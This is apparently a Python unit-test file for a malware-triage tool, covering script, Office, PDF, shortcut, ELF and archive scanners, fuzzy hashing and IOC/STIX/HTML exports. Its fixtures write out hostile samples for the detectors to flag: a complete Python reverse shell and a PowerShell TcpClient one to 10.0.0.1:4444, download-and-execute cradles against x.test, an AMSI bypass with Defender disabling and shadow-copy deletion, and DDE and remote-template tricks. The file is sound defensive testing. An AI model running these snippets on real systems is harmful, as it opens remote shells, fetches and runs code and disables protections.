"""Round 3: more file types, similarity hashing, exports. Pure logic is tested for real; Qt code by source checks."""
import csv
import gzip
import io
import os
import random
import struct
import tarfile
import tempfile
import unittest
import zipfile
from contextlib import closing
from unittest import mock

import main
import scoring
from analyzers import archive_scan, elf_scan, filetype, formats, lnk_scan, office_scan, pdf_scan, script_scan, similarity
from ryzage_gui.core import exporters, viewmodel
from ryzage_gui.core.history import HistoryStore
from tests.test_gui_dashboard import report as sample_report


def write(dirname, name, data):
    path = os.path.join(dirname, name)
    with open(path, "wb") as fh:
        fh.write(data if isinstance(data, bytes) else data.encode())
    return path


def fams(result):
    return {f["family"] for f in result["findings"]}


class ScriptTests(unittest.TestCase):
    def test_downloader_and_bypass_are_found(self):
        text = "powershell -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')\""
        self.assertTrue({"download", "powershell", "execution"} <= {f["family"] for f in script_scan.analyze_text(text)})

    def test_amsi_defender_and_backups(self):
        text = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); Set-MpPreference -DisableRealtimeMonitoring 1\nvssadmin delete shadows /all"
        self.assertTrue({"defense_evasion", "ransomware"} <= {f["family"] for f in script_scan.analyze_text(text)})

    def test_plain_script_is_quiet(self):
        self.assertEqual(script_scan.analyze_text("echo hello\nset X=1\n"), [])

    def test_utf16_script_is_decoded(self):
        raw = b"\xff\xfe" + "Invoke-Expression $x".encode("utf-16-le")
        self.assertIn("Invoke-Expression", script_scan.decode_text(raw))

    def test_char_code_building(self):
        text = "&".join("chr(%d)" % (65 + i % 20) for i in range(20))
        self.assertIn("obfuscation", {f["family"] for f in script_scan.analyze_text(text)})

    def test_python_reverse_shell_chain_is_high_risk(self):
        text = (
            "import socket, subprocess, os\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "s.connect(('10.0.0.1', 4444))\n"
            "os.dup2(s.fileno(), 0)\n"
            "os.dup2(s.fileno(), 1)\n"
            "os.dup2(s.fileno(), 2)\n"
            "subprocess.call(['/bin/sh', '-i'])\n"
        )
        findings = script_scan.analyze_text(text)
        self.assertIn("reverse_shell", {f["family"] for f in findings})
        risk = scoring.compute_score({"valid_pe": False}, {"overall_entropy": 0}, {}, {"matches": []}, {},
                                     file_info={"kind": "script"},
                                     format_result={"applicable": True, "type": "script", "findings": findings})
        self.assertEqual(risk["score"], 45)
        self.assertEqual(risk["verdict"], "HIGH")

    def test_a_plain_socket_client_is_not_a_reverse_shell(self):
        text = ("import socket\n"
                "s = socket.socket()\n"
                "s.connect(('example.com', 80))\n"
                "s.send(b'GET / HTTP/1.0')\n"
                "print(s.recv(1024))\n")
        self.assertNotIn("reverse_shell", {f["family"] for f in script_scan.analyze_text(text)})

    def test_powershell_tcpclient_handoff_is_a_reverse_shell(self):
        text = ('$c = New-Object System.Net.Sockets.TcpClient("10.0.0.1",4444)\n'
                '$s = $c.GetStream()\n'
                'iex (New-Object IO.StreamReader($s)).ReadToEnd()\n')
        self.assertIn("reverse_shell", {f["family"] for f in script_scan.analyze_text(text)})


class OfficeTests(unittest.TestCase):
    def make_docx(self, parts):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            for name, data in parts.items():
                zf.writestr(name, data)
        return buf.getvalue()

    def test_macro_with_autoopen(self):
        raw = self.make_docx({"word/vbaProject.bin": b"Sub AutoOpen()\nCreateObject(\"WScript.Shell\")\nEnd Sub"})
        with tempfile.TemporaryDirectory() as d:
            result = office_scan.analyze_ooxml(write(d, "a.docm", raw))
        self.assertEqual(fams(result), {"document_macro", "execution"})
        self.assertTrue(any("automatically" in f["label"] for f in result["findings"]))

    def test_remote_template(self):
        rels = '<Relationships><Relationship Type="http://x/attachedTemplate" Target="http://evil.test/t.dotm" TargetMode="External"/></Relationships>'
        with tempfile.TemporaryDirectory() as d:
            result = office_scan.analyze_ooxml(write(d, "a.docx", self.make_docx({"word/_rels/settings.xml.rels": rels})))
        self.assertIn("document_exploit", fams(result))

    def test_dde(self):
        with tempfile.TemporaryDirectory() as d:
            result = office_scan.analyze_ooxml(write(d, "a.docx", self.make_docx({"word/document.xml": "<w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe</w:instrText>"})))
        self.assertIn("document_exploit", fams(result))

    def test_clean_docx(self):
        with tempfile.TemporaryDirectory() as d:
            result = office_scan.analyze_ooxml(write(d, "a.docx", self.make_docx({"word/document.xml": "<w:t>hi</w:t>"})))
        self.assertEqual(result["findings"], [])

    def test_ooxml_budget_and_cancellation(self):
        raw = self.make_docx({"word/document.xml": "<w:t>more than four bytes</w:t>"})
        with tempfile.TemporaryDirectory() as d:
            path = write(d, "a.docx", raw)
            with mock.patch.object(office_scan, "MAX_ARCHIVE_SCAN_BYTES", 4):
                result = office_scan.analyze_ooxml(path)
            self.assertFalse(result["complete"])
            self.assertTrue(any(f.startswith("Inspection incomplete:") for f in result["facts"]))
            with self.assertRaises(archive_scan.ScanCancelled):
                office_scan.analyze_ooxml(path, is_cancelled=lambda: True)

    def test_old_ole_equation_and_macro(self):
        blob = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + "Macros VBA AutoOpen Equation.3".encode("utf-16-le")
        with tempfile.TemporaryDirectory() as d:
            result = office_scan.analyze_ole(write(d, "a.doc", blob))
        self.assertTrue({"document_macro", "document_exploit"} <= fams(result))


class PdfTests(unittest.TestCase):
    def test_javascript_openaction(self):
        result = pdf_scan.analyze_bytes(b"%PDF-1.4\n1 0 obj<</OpenAction 2 0 R /JS (app.alert(1))>>endobj")
        self.assertIn("pdf_active", fams(result))
        self.assertEqual(max(f["points"] for f in result["findings"]), 10)

    def test_hex_hidden_names(self):
        result = pdf_scan.analyze_bytes(b"%PDF-1.4\n<</J#61vaScript 1 /Op#65nAction 2 /L#61unch 3>>")
        self.assertTrue({"pdf_active", "obfuscation"} <= fams(result))

    def test_plain_pdf_quiet(self):
        self.assertEqual(pdf_scan.analyze_bytes(b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj")["findings"], [])


def make_lnk(args, target="C:\\Windows\\System32\\cmd.exe", window=1, pad=0):
    header = bytearray(76)
    struct.pack_into("<I", header, 0, 0x4C)
    header[4:20] = bytes.fromhex("0114020000000000c000000000000046")      # the shortcut class id every real .lnk has
    flags = 0x8 | 0x20 | 0x80                                # relative path, arguments, unicode
    struct.pack_into("<I", header, 20, flags)
    struct.pack_into("<I", header, 0x3C, window)
    body = b""
    for text in (target, args):
        body += struct.pack("<H", len(text)) + text.encode("utf-16-le")
    return bytes(header) + body + b"\x00" * pad


class LnkTests(unittest.TestCase):
    def test_powershell_shortcut(self):
        data = make_lnk("-w hidden -enc " + "QQBBAEEA" * 8, target="powershell.exe", window=7)
        result = lnk_scan.analyze_bytes(data)
        self.assertIn("shortcut_abuse", fams(result))
        self.assertTrue(any("arguments" in f for f in result["facts"]))

    def test_oversized(self):
        result = lnk_scan.analyze_bytes(make_lnk("/c dir", pad=200000))
        self.assertTrue(any("bytes" in f["label"] for f in result["findings"]))

    def test_normal_shortcut_quiet(self):
        data = make_lnk("", target="notes.txt")
        self.assertEqual(lnk_scan.analyze_bytes(data)["findings"], [])


class LnkPipelineTests(unittest.TestCase):
    def test_real_lnk_is_recognised_and_scored(self):
        with tempfile.TemporaryDirectory() as d:
            path = write(d, "c.lnk", make_lnk("-w hidden -enc " + "QQBB" * 20, "powershell.exe", 7))
            self.assertEqual(filetype.identify(path)["kind"], "lnk")
            report = main.analyze_file(path)
        self.assertEqual(report["format_analysis"]["type"], "lnk")
        self.assertGreaterEqual(report["risk_assessment"]["score"], 10)


class FakePefileTests(unittest.TestCase):
    def test_pe_fingerprints_with_a_stand_in_pefile(self):
        import sys
        import types
        import tempfile
        parsed = []
        parsed_directories = []

        class Section:
            def __init__(self, data):
                self.data = data

            def get_data(self):
                return self.data

        class PE:
            def __init__(self, data=None, fast_load=False):
                self.data = data
                self.fast_load = fast_load
                parsed.append((data, fast_load))
                self.sections = [Section(b"A" * 1000), Section(b"tiny")]

            def get_imphash(self):
                return "deadbeef"

            def parse_data_directories(self, directories=None):
                parsed_directories.append(directories)

            def close(self):
                pass

        stub = types.ModuleType("pefile")
        stub.PE = PE
        stub.DIRECTORY_ENTRY = {"IMAGE_DIRECTORY_ENTRY_IMPORT": 1}
        saved = sys.modules.get("pefile")
        sys.modules["pefile"] = stub
        try:
            with tempfile.TemporaryDirectory() as folder:
                path = os.path.join(folder, "sample.exe")
                with open(path, "wb") as sample:
                    sample.write(b"PE test data")
                result = similarity.pe_fingerprints(path)
        finally:
            if saved is None:
                del sys.modules["pefile"]
            else:
                sys.modules["pefile"] = saved
        self.assertEqual(result["imphash"], "deadbeef")
        self.assertEqual(len(result["section_hashes"]), 1)
        self.assertEqual(parsed, [(b"PE test data", True)])
        self.assertEqual(parsed_directories, [[1]])


class ArchiveTests(unittest.TestCase):
    def test_zip_risks(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("invoice.pdf.exe", b"MZ")
            zf.writestr("../evil.dll", b"x")
        with tempfile.TemporaryDirectory() as d:
            result = archive_scan.analyze_zip(write(d, "a.zip", buf.getvalue()))
        text = " ".join(f["label"] for f in result["findings"])
        self.assertIn("double extension", text)
        self.assertIn("escapes", text)

    def test_zip_plain_docs_quiet(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("notes.txt", b"hi")
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(archive_scan.analyze_zip(write(d, "a.zip", buf.getvalue()))["findings"], [])

    def test_zip_entry_limit_is_incomplete(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("a.txt", b"a")
            zf.writestr("b.txt", b"b")
        with tempfile.TemporaryDirectory() as d, mock.patch.object(archive_scan, "MAX_ENTRIES", 1):
            result = archive_scan.analyze_zip(write(d, "a.zip", buf.getvalue()))
        self.assertFalse(result["complete"])
        self.assertIn("entry count exceeds", result["facts"][-1])

    def test_zip_directory_limit_and_zip64_offset_sentinel(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("a.txt", b"a")
        raw = bytearray(buf.getvalue())
        eocd_pos = raw.rfind(b"PK\x05\x06")
        eocd = struct.unpack_from("<4s4H2LH", raw, eocd_pos)
        count, directory_size, directory_offset = eocd[4], eocd[5], eocd[6]
        zip64_record = struct.pack("<4sQ2H2L4Q", b"PK\x06\x06", 44, 45, 45, 0, 0,
                                   count, count, directory_size, directory_offset)
        locator = struct.pack("<4sLQL", b"PK\x06\x07", 0, eocd_pos, 1)
        raw[eocd_pos:eocd_pos] = zip64_record + locator
        zip64_eocd_pos = eocd_pos + len(zip64_record) + len(locator)
        struct.pack_into("<4s4H2LH", raw, zip64_eocd_pos, b"PK\x05\x06", 0, 0,
                         0xFFFF, 0xFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0)
        with tempfile.TemporaryDirectory() as d:
            path = write(d, "a.zip", bytes(raw))
            self.assertEqual(archive_scan.zip_directory_info(path), (count, directory_size))
            with mock.patch.object(archive_scan, "MAX_ZIP_DIRECTORY_BYTES", 0):
                result = archive_scan.analyze_zip(path)
        self.assertFalse(result["complete"])
        self.assertIn("central directory exceeds", result["facts"][-1])

    def test_tar_entry_limit_and_cancellation(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            for name in ("a.exe", "b.txt"):
                info = tarfile.TarInfo(name)
                info.size = 1
                tf.addfile(info, io.BytesIO(b"x"))
        with tempfile.TemporaryDirectory() as d:
            path = write(d, "a.tar", buf.getvalue())
            with mock.patch.object(archive_scan, "MAX_ENTRIES", 1):
                result = archive_scan.analyze_tar(path)
            self.assertFalse(result["complete"])
            self.assertEqual(result["findings"][0]["family"], "archive_risk")
            with self.assertRaises(archive_scan.ScanCancelled):
                archive_scan.analyze_tar(path, is_cancelled=lambda: True)

    def test_tar_decompression_and_time_limits_are_incomplete(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            info = tarfile.TarInfo("large.bin")
            info.size = 4096
            tf.addfile(info, io.BytesIO(b"x" * info.size))
        with tempfile.TemporaryDirectory() as d:
            path = write(d, "a.tar", buf.getvalue())
            with mock.patch.object(archive_scan, "MAX_ARCHIVE_SCAN_BYTES", 512):
                by_bytes = archive_scan.analyze_tar(path)
            with mock.patch.object(archive_scan, "MAX_ARCHIVE_SCAN_SECONDS", 0):
                by_time = archive_scan.analyze_tar(path)
        self.assertFalse(by_bytes["complete"])
        self.assertFalse(by_time["complete"])

    def test_tar_and_gzip_tar_contents_are_scanned(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            info = tarfile.TarInfo("setup.exe")
            info.size = 1
            tf.addfile(info, io.BytesIO(b"x"))
        with tempfile.TemporaryDirectory() as d:
            tar_path = write(d, "a.tar", buf.getvalue())
            gzip_path = write(d, "a.tar.gz", gzip.compress(buf.getvalue()))
            self.assertTrue(any("program/script" in f["label"]
                                for f in archive_scan.analyze_tar(tar_path)["findings"]))
            self.assertTrue(any("program/script" in f["label"]
                                for f in archive_scan.analyze_tar(gzip_path)["findings"]))

    def test_encrypted_flag(self):
        entries = [("a.txt", 5, 5)]
        self.assertTrue(archive_scan._judge(entries, encrypted=1))

    def test_zip_bomb_ratio(self):
        findings = archive_scan._judge([("a.bin", 10, 10)], 0, 1000, 600 * 1024 * 1024)
        self.assertTrue(any("zip bomb" in f["label"] for f in findings))

    def test_iso_detected_by_filetype(self):
        with tempfile.TemporaryDirectory() as d:
            raw = b"\x00" * 0x8001 + b"CD001" + b"\x00" * 100
            info = filetype.identify(write(d, "disc.iso", raw))
        self.assertEqual(info["kind"], "iso")


class ElfTests(unittest.TestCase):
    def test_elf_strings(self):
        data = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + struct.pack("<HH", 2, 62) + b"UPX! curl http://x.test/a | sh crontab"
        result = elf_scan.analyze_bytes(data)
        self.assertTrue({"packer_signature", "download", "persistence"} <= fams(result))
        self.assertIn("64-bit", result["facts"][0])


class DispatchTests(unittest.TestCase):
    def run_one(self, name, data):
        with tempfile.TemporaryDirectory() as d:
            path = write(d, name, data)
            return formats.analyze(path, filetype.identify(path))

    def test_script_routes(self):
        result = self.run_one("a.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://x.test')")
        self.assertEqual(result["type"], "script")
        self.assertIn("download", fams(result))

    def test_pe_and_unknown_not_applicable(self):
        self.assertFalse(self.run_one("a.bin", os.urandom(300))["applicable"])

    def test_docx_routes_to_office(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
        self.assertEqual(self.run_one("a.docx", buf.getvalue())["type"], "office")

    def test_tar_routes_to_archive_scanner(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            info = tarfile.TarInfo("setup.exe")
            info.size = 1
            tf.addfile(info, io.BytesIO(b"x"))
        result = self.run_one("a.tar", buf.getvalue())
        self.assertEqual(result["type"], "archive")
        self.assertTrue(any("program/script" in f["label"] for f in result["findings"]))

    def test_damaged_zip_is_handled(self):
        self.assertEqual(self.run_one("a.zip", b"PK\x03\x04" + b"\x00" * 50)["type"], "archive")

    def test_scoring_uses_format_findings(self):
        fmt = {"applicable": True, "type": "pdf", "findings": [{"family": "pdf_active", "points": 12, "label": "Launch"}]}
        risk = scoring.compute_score({"valid_pe": False}, {"overall_entropy": 0}, {}, {"matches": []}, {},
                                     file_info={"kind": "pdf"}, format_result=fmt)
        self.assertEqual(risk["score"], 12)
        self.assertTrue(any("PDF active content" in r for r in risk["reasons"]))

    def test_full_pipeline_on_a_script(self):
        with tempfile.TemporaryDirectory() as d:
            path = write(d, "x.ps1", "powershell -nop -w hidden -enc " + "QUJD" * 30 + "\nIEX (New-Object Net.WebClient).DownloadString('http://x.test/z')\nSet-MpPreference -DisableRealtimeMonitoring $true")
            report = main.analyze_file(path)
        self.assertEqual(report["format_analysis"]["type"], "script")
        self.assertNotEqual(report["risk_assessment"]["verdict"], scoring.NO_INDICATORS)
        self.assertIn("similarity", report)


class SimilarityTests(unittest.TestCase):
    def setUp(self):
        random.seed(7)
        self.a = bytes(random.getrandbits(8) for _ in range(200000))

    def test_identical_and_near(self):
        near = bytearray(self.a)
        for i in (500, 80000):
            near[i] ^= 0xFF
        d1, d2 = similarity.fuzzy_hash(self.a), similarity.fuzzy_hash(bytes(near))
        self.assertEqual(similarity.compare(d1, d1), 100)
        self.assertGreaterEqual(similarity.compare(d1, d2), 80)

    def test_unrelated_is_zero(self):
        other = bytes(random.getrandbits(8) for _ in range(200000))
        self.assertEqual(similarity.compare(similarity.fuzzy_hash(self.a), similarity.fuzzy_hash(other)), 0)

    def test_small_input_has_no_hash(self):
        self.assertIsNone(similarity.fuzzy_hash(b"tiny"))

    def test_bad_digests(self):
        self.assertEqual(similarity.compare("junk", "6:a:b"), 0)

    def test_history_finds_related_files(self):
        with tempfile.TemporaryDirectory() as d, closing(HistoryStore(os.path.join(d, "h.db"))) as store:

            def rep(name, sha, data, imp=None):
                r = sample_report()
                r["file"] = os.path.join(d, name)
                r["hashes"] = {"sha256": sha, "md5": "m", "sha1": "s"}
                r["similarity"] = {"available": True, "imphash": imp, "fuzzy": similarity.fuzzy_hash(data), "section_hashes": []}
                return r
            near = bytearray(self.a)
            near[1000] ^= 0xFF
            first = rep("one.bin", "a" * 64, self.a, imp="IMP1")
            store.add(first)
            store.add(rep("two.bin", "b" * 64, bytes(near), imp="IMP2"))
            store.add(rep("three.bin", "c" * 64, os.urandom(200000), imp="IMP1"))
            probe = rep("probe.bin", "d" * 64, self.a, imp="IMP1")
            matches = store.similar_to(probe)
            names = {m["filename"] for m in matches}
            self.assertEqual(names, {"one.bin", "two.bin", "three.bin"})
            self.assertTrue(any("imphash" in w for m in matches for w in m["why"]))
            self.assertEqual(store.similar_to(first)[0]["filename"] in names, True)
            self.assertNotIn("one.bin", {m["filename"] for m in store.similar_to(first)})   # same sha is the same file
            store.clear()
            self.assertEqual(store.similar_to(probe), [])

    def test_viewmodel_text(self):
        self.assertIn("No similar files", viewmodel.format_similar([], {"similarity": {"available": True, "fuzzy": "3:a:b"}}))
        self.assertIn("No fingerprint", viewmodel.format_similar([], {}))
        text = viewmodel.format_similar([{"filename": "x.exe", "verdict": "HIGH", "score": 70, "why": ["content 90% alike"], "path": "C:/x.exe"}], {"similarity": {"available": True, "fuzzy": "3:a:b"}})
        self.assertIn("content 90% alike", text)


class ExportTests(unittest.TestCase):
    def make(self):
        r = sample_report()
        r["string_analysis"] = {"urls": ["http://evil.example/a"], "ips": ["8.8.4.4"]}
        r["similarity"] = {"available": True, "imphash": "abc123", "fuzzy": "96:abc:def"}
        r["format_analysis"] = {"applicable": True, "type": "pdf", "findings": [{"family": "pdf_active", "points": 7, "label": "JS <b>"}], "facts": []}
        return r

    def test_ioc_csv_and_formula_guard(self):
        r = self.make()
        r["string_analysis"]["urls"] = ["=HYPERLINK(1)"]
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "i.csv")
            count = exporters.export_iocs_csv(r, path)
            rows = list(csv.reader(open(path, encoding="utf-8")))
        self.assertEqual(count, len(rows) - 1)
        self.assertEqual(rows[0][:3], ["type", "value", "defanged"])
        self.assertTrue(any(row[1] == "'=HYPERLINK(1)" for row in rows))

    def test_stix_is_well_formed_and_stable(self):
        import datetime
        r = self.make()
        now = datetime.datetime(2026, 11, 2, tzinfo=datetime.timezone.utc)
        b1, b2 = exporters.stix_bundle(r, now), exporters.stix_bundle(r, now)
        self.assertEqual(b1, b2)
        self.assertEqual(b1["type"], "bundle")
        ids = [o["id"] for o in b1["objects"]]
        self.assertEqual(len(ids), len(set(ids)))
        for o in b1["objects"]:
            self.assertTrue(o["id"].startswith(o["type"] + "--"))
        inds = [o for o in b1["objects"] if o["type"] == "indicator"]
        self.assertTrue(any(o["pattern"].startswith("[url:value") for o in inds))
        self.assertTrue(all(o["indicator_types"] for o in inds))

    def test_stix_quote_escaping(self):
        self.assertEqual(exporters._stix_quote("a'b\\c"), "a\\'b\\\\c")

    def test_stix_benign_for_clean(self):
        r = self.make()
        r["risk_assessment"]["verdict"] = "NO INDICATORS FOUND (not a guarantee)"
        inds = [o for o in exporters.stix_bundle(r)["objects"] if o["type"] == "indicator"]
        self.assertEqual(inds[0]["indicator_types"], ["benign"])

    def test_html_has_new_sections_escaped(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "r.html")
            exporters.export_html(self.make(), path, similar=[{"filename": "<i>x", "verdict": "HIGH", "why": ["w"]}])
            text = open(path, encoding="utf-8").read()
        self.assertIn("File-format check", text)
        self.assertIn("Fingerprints", text)
        self.assertIn("&lt;i&gt;x", text)
        self.assertNotIn("<i>x", text)
        self.assertIn("JS &lt;b&gt;", text)

    def test_render_html_returns_string(self):
        self.assertTrue(exporters.render_html(self.make()).startswith("<!doctype html>"))


class QtSourceChecks(unittest.TestCase):
    def read(self, rel):
        with open(rel, encoding="utf-8") as fh:
            return fh.read()

    def test_detail_panel_wiring(self):
        src = self.read("ryzage_gui/ui/detail.py")
        for needle in ("similar_provider", "Similar files", "More exports", "_export_more", "export_iocs_csv", "export_stix", "pdfexport"):
            self.assertIn(needle, src)
        main_src = self.read("ryzage_gui/ui/main_window.py")
        self.assertEqual(main_src.count("similar_provider"), 2)

    def test_pdf_export_is_lazy_and_guarded(self):
        src = self.read("ryzage_gui/core/pdfexport.py")
        self.assertIn("RuntimeError", src)
        self.assertIn("QPdfWriter", src)


if __name__ == "__main__":
    unittest.main()


class WindowsTestFixes(unittest.TestCase):
    """Fixes from the first Windows test of 2.38.109 (videos and screenshot, 2 Nov)."""
    def read(self, rel):
        with open(rel, encoding="utf-8") as fh:
            return fh.read()

    def test_settings_page_scrolls_instead_of_squashing(self):
        src = self.read("ryzage_gui/ui/pages.py")
        body = src[src.index("class SettingsPage"):]
        body = body[:body.index("def _build_updates_card")]
        self.assertIn("QScrollArea()", body)
        self.assertIn("setWidgetResizable(True)", body)
        self.assertIn("ScrollBarAlwaysOff", body)

    def test_stream_slows_but_does_not_stop_while_scrolling(self):
        stream = self.read("ryzage_gui/ui/streambg.py")
        self.assertIn("def soften", stream)
        self.assertIn("self._soft_n % 3", stream)
        self.assertIn("stream.soften(220)", self.read("ryzage_gui/ui/main_window.py"))
